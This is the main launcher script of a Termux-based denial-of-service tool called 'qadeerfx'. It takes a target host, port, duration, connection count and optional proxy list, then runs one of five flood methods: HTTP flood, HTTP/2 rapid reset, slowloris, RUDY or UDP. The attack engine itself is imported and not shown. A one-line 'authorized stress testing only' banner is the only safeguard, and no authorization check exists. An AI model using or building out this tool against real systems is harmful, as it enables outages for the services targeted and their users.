#!/usr/bin/env python3
# main.py — qadeerfx auto-run entry point

import argparse
import sys

from core.engine import run_attack


BANNER = r"""
  ___  ___  ___  ___  ___  ___  _  _  ___  _  _
 | _ \/ _ \| _ \| __|| __|| __|| \| || __|| \| |
 |   / (_) |  _/| _| | _| | _| | .` || _| | .` |
 |_|_\\__\_|_|  |___||___||_|  |_|\_||_|  |_|\_|
      qadeerfx  |  authorized stress testing only
"""


def parse_args():
    p = argparse.ArgumentParser(
        description="qadeerfx — Termux stress testing tool"
    )

    p.add_argument(
        "--method",
        choices=["http", "rapidreset", "slowloris", "rudy", "udp"],
        default=None,
    )
    p.add_argument("--target", default=None)
    p.add_argument("--port", type=int, default=443)
    p.add_argument("--duration", type=int, default=60)
    p.add_argument("--connections", type=int, default=100)
    p.add_argument("--proxy-file", default=None)

    return p.parse_args()


def interactive():
    print(BANNER)
    print("[1] http   [2] rapidreset   [3] slowloris   [4] rudy   [5] udp")

    choice = input("method > ").strip()
    mapping = {
        "1": "http",
        "2": "rapidreset",
        "3": "slowloris",
        "4": "rudy",
        "5": "udp",
    }
    method = mapping.get(choice, "http")

    target = input("target (url or ip) > ").strip()
    port = int(input("port (443/80/53...) > ").strip() or "443")
    duration = int(input("duration sec > ").strip() or "60")
    connections = int(input("connections/threads > ").strip() or "100")
    proxy = input("proxy file (blank=none) > ").strip() or None

    return argparse.Namespace(
        method=method,
        target=target,
        port=port,
        duration=duration,
        connections=connections,
        proxy_file=proxy,
    )


def main():
    args = parse_args()

    if not args.target:
        args = interactive()

    print(BANNER)
    run_attack(args)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n[!] exited")
        sys.exit(0)